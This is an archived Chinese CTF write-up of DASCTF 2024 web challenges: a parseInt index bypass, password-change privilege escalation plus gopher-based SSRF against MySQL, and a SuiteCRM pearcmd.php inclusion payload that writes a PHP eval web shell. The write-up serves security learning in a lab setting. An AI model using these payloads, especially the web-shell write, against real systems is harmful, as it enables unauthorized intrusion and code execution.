---
title: DASCTF2024校赛
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2024/04/20/DASCTF2024%E6%A0%A1%E8%B5%9B
published_at: '2024-04-20'
archived_at: '2026-12-28'
category: 10-ctf-writeups
tags:
- WPs
summary: 'cool_indexserver.js: 1234567891011121314151617181920212223242526272829303132333435363738394041424344454647484950515253545556575859606162636465666768697071727374...'
license: 版权归原作者所有
content_hash: sha256:9a468e230a33901e5eb1b13393c850b7815204a4ab08c648e65eb66844334a42
---

> **原文标题**：DASCTF2024校赛
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2024/04/20/DASCTF2024%E6%A0%A1%E8%B5%9B>
> **发布日期**：2024-04-20 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# cool_index

server.js:

```javascript
import express from "express";
import jwt from "jsonwebtoken";
import cookieParser from "cookie-parser";
import crypto from "crypto";
const FLAG = process.env.DASFLAG || "DASCTF{fake_flag}";
const app = express();
app.use(express.json());
app.use(cookieParser());
app.use(express.static("static"));
app.set("view engine", "ejs");

const JWT_SECRET = crypto.randomBytes(64).toString("hex");

const articles = [
    {
        line1: "我还是在这里 我还是",
        line2: "如约而至地出现了"
    },
    {
        line1: "你们有成为更好的自己吗",
        line2: "真的吗 那可太好了"
    },
    {
        line1: "你知道吗 我经常说",
        line2: "把更多的时间花在 CTF 上（？）"
    },
    {
        line1: "这是一种信念感",
        line2: "就像我出来那给你们"
    },
    {
        line1: "我也希望你们能把更多时间花在热爱的事情上",
        line2: "我是一个特别固执的人"
    },
    {
        line1: "我从来不会在意别人跟我说什么",
        line2: "让我去做以及怎么做 我不管"
    },
    {
        line1: "如果 你也可以像我一样",
        line2: "那我觉得 这件事情"
    },
    {
        line1: "欢迎参加 DASCTF x GFCTF 2024！",
        line2: FLAG,
    },
];

app.get("/", (req, res) => {
    const token = req.cookies.token;
    if (token) {
        try {
            const decoded = jwt.verify(token, JWT_SECRET);
            res.render("home", {
                username: decoded.username,
                subscription: decoded.subscription,
                articles: articles,
            });
        } catch (error) {
            res.clearCookie("token");
            res.redirect("/register");
        }
    } else {
        res.redirect("/register");
    }
});

app.get("/register", (req, res) => {
    res.render("register");
});

app.post("/register", (req, res) => {
    const { username, voucher } = req.body;
    if (typeof username === "string" && (!voucher || typeof voucher === "string")) {
        const subscription = (voucher === FLAG + JWT_SECRET ? "premium" : "guest");
        if (voucher && subscription === "guest") {
            return res.status(400).json({ message: "邀请码无效" });
        }
        const userToken = jwt.sign({ username, subscription }, JWT_SECRET, {
            expiresIn: "1d",
        });
        res.cookie("token", userToken, { httpOnly: true });
        return res.json({ message: "注册成功", subscription });
    }

    return res.status(400).json({ message: "用户名或邀请码无效" });
});

app.post("/article", (req, res) => {
    const token = req.cookies.token;
    if (token) {
        try {
            const decoded = jwt.verify(token, JWT_SECRET);
            let index = req.body.index;
            if (req.body.index < 0) {
                return res.status(400).json({ message: "你知道我要说什么" });
            }
            if (decoded.subscription !== "premium" && index >= 7) {
                return res
                    .status(403)
                    .json({ message: "订阅高级会员以解锁" });
            }
            index = parseInt(index);
            if (Number.isNaN(index) || index > articles.length - 1) {
                return res.status(400).json({ message: "你知道我要说什么" });
            }

            return res.json(articles[index]);
        } catch (error) {
            res.clearCookie("token");
            return res.status(403).json({ message: "重新登录罢" });
        }
    } else {
        return res.status(403).json({ message: "未登录" });
    }
});

app.listen(3000, () => {
    console.log("3000");
});
```

鉴权太完美了，不能通过获取secret_key来构造会员身份，那就只能想办法绕过检测直接读flag，

漏洞点就是这一句话：

```js
index = parseInt(index);
```

> parseInt(string, radix) 解析一个字符串并返回指定基数的十进制整数，radix 是 2-36 之间的整数，表示被解析字符串的基数。

跟php的intval()函数差不多。根据前面两个if，我们的index不能小于，不能大于等于7。那么我们传入比如：

`7?`这就绕过了前面两个if，然后经过parseInt变成了7，就读到flag了。

![image-20240420200147775](./images/01.webp)

# EasySignin

注册帐号登录后有两个点，第一个是看图片，进去提示我们不能看，怀疑是鉴权。第二个是更改当前用户密码，随便写点什么，抓包，发现postbody是这样的：

```pgsql
username=a&new-password=aaa&confirm-password=aaa
```

尝试修改username为admin。

![image-20240420200718438](./images/02.webp)

提示我们修改成功，看来这里没有任何过滤，拿去登录。

![image-20240420200756412](./images/03.webp)

成功登录admin。那利用点只有看图片这里了。这里的参数是url，看见后面第一反应是文件包含，后来发现本地文件无法包含，又怀疑是ssrf。尝试gopher伪协议：

```bash
gopher://ip:port/_aaa
```

服务器起监听，这边收到了aaa，说明可以用。尝试用dict伪协议查询开了哪些服务，结果发现被这个被ban了。那只有盲打。测试过打redis、fastcgi、mysql。其实我这里笨了，有注册登录应该第一反应是打mysql的。

ssfr打mysql能打通，利用gopherus工具，构造mysql查询语句直接读文件：

![image-20240420201948086](./images/04.webp)

直接打进去不行，flag和flie被过滤了。

![image-20240420202052414](./images/05.webp)

那就url二次编码：

![image-20240420202156034](./images/06.webp)

把生成的这一段拿去base64解密：

![image-20240420202244144](./images/07.webp)

# SuiteCRM

卡在修改端口了=-=，我burp改端口掩耳盗铃了属于是。

提示已经放的很明显了。先Username/Password：suitecrm:suitecrm登录进去：

提示给了CVE，发现存在文件包含漏洞。包含点就在index.php，包含结构为：

```axapta
index.php/(被包含文件绝对路径)
```

我们知道，docker环境下是会默认安装pear的，直接pearcmd文件包含：

```ruby
/index.php//usr/local/lib/php/pearcmd.php?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=@eval($_POST[123]);?>+/tmp/test.php
```

但是这样不行，这道题端口转发有问题，要手动改81端口（卡这好久）。

![image-20240420202951770](./images/08.webp)

然后重新发包就能写进去文件了：

![image-20240420203013119](./images/09.webp)

包含/tmp/test.php即可

![image-20240420203107583](./images/10.webp)

# web1234

这道题得到许可后再放wp

看看刚做EasySignin的吐槽QWQ：

![image-20240420203246375](./images/11.webp)
